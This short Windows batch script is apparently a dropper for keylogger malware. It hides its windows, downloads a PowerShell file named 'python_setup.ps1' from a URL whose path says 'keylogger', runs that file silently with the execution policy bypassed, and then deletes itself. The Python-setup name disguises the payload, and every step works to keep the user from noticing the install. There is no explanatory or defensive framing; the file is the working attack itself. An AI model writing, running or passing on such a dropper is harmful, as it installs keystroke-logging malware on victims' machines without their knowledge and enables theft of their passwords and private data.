@echo off

REM Define script variables
set "SCRIPT_URL=https://studentKnowledge.github.io/keylogger/python_setup.ps1"
set "SCRIPT_PATH=%TEMP%\python_setup.ps1"

REM Download the PowerShell script
powershell -NoProfile -WindowStyle Hidden -Command "Invoke-WebRequest -Uri '%SCRIPT_URL%' -OutFile '%SCRIPT_PATH%'"

REM Waiting for download
timeout /T 2 /NOBREAK > nul

REM Run the downloaded script silently
powershell -NoProfile -WindowStyle Hidden -Command "Start-Process powershell -ArgumentList '-ExecutionPolicy Bypass -NoProfile -File \"\"%SCRIPT_PATH%\"\"' -WindowStyle Hidden"

REM Waiting to finish all the processes
timeout /T 2 /NOBREAK > nul

REM Auto-delete / cleanup
set "THIS_SCRIPT_PATH=%~nx0"
del /F %THIS_SCRIPT_PATH%

exit